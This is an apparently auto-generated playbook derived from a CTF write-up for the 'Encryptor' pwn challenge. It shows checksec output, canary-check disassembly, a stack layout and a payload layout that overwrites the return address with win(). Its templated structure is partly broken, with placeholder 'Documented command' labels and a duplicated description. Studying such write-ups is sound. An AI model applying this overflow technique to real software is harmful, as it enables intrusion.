# Imported HTML

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-C38DC6B02DFB2325`
> Repository: ept-team/equinor-ctf-2025
> Original path: writeups/pwn/Encryptor/coldboots/README.md
> Source: https://github.com/ept-team/equinor-ctf-2025/blob/98ff144e0fb6b99be4d85ddb6eaa17aa6a81568d/writeups/pwn/Encryptor/coldboots/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** Equinor CTF 2025
**Difficulty:** 

## Description

Remote running the binary. Goal is to call win() which reads flag.txt. We are given the binary, and it's compiled with symbols, and stack protecetion. Yay! All batteries included:

## Concept

Remote running the binary. Goal is to call win() which reads flag.txt. We are given the binary, and it's compiled with symbols, and stack protecetion. Yay! All batteries included:

## Objective

Reproduce the documented solution for Imported HTML and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

python, pwntools, gdb, checksec

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** Team: coldboots (https://ctftime.org/team/144114/)
Author: @ciphr
Date: 11.11.2025

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```bash
./encryptor
Welcome to the EPT encryptor!
Please behave yourself, and remember to stay away from a certain function at 0x5880c82294f0!
1. Encrypt a message
2. Reset the key and encrypt again
3. Change offset
4. Exit
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```bash
checksec encryptor
 Arch: amd64-64-little
 RELRO: Full RELRO
 Stack: Canary found
 NX: NX enabled
 PIE: PIE enabled
 SHSTK: Enabled
 IBT: Enabled
 Stripped: No
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

Documented artifact:
0x00000000000018b8 : mov rax,QWORD PTR fs:0x28 # prolog
 0x00000000000018c1 : mov QWORD PTR [rbp-0x8],rax # canary(rbp-0x8) = FS:0x28

 ...

 0x0000000000001a8c : mov rdx,QWORD PTR [rbp-0x8] 
 0x0000000000001a90 : sub rdx,QWORD PTR fs:0x28 
 0x0000000000001a99 : je 0x000000001aa0

0x0000000000001a9b : call 0x000000001100  # canary(rbp-0x8) == FS:0x28 ???

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

**Expected:** [ ---64bit 8byte memory --]

[ buf_in[0..7] ] @rbp-240-0x10 = rbp-0x100
[ buf_in[8..16] ] @rbp-0xf8
..
[ buf_in[232..239] ] @rbp-0x18
[ 1byte offset (+align) ] @rbp-0x10
[ stack canary (FS:0x28) ] @rbp-0x8 <--- this is where your eyes should look: the infamous canary!
[ caller RBP ] @rbp
[ caller return address ] @rbp+8
..

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

Documented artifact:
AAAAAAAA buf_in[0..7]
AAAAAAAA buf_in[8..16]
..
AAAAAAAA buf_in[232..239]
AAAAAAAA 1byte offset + junk
 CANARY null prefixed 8byte canary
AAAAAAAA old RBP
 RET new return address => RIP = win()

## Source

- Repository: `ept-team/equinor-ctf-2025`
- Path: `writeups/pwn/Encryptor/coldboots/README.md`
- Commit: `98ff144e0fb6b99be4d85ddb6eaa17aa6a81568d`
- URL: https://github.com/ept-team/equinor-ctf-2025/blob/98ff144e0fb6b99be4d85ddb6eaa17aa6a81568d/writeups/pwn/Encryptor/coldboots/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
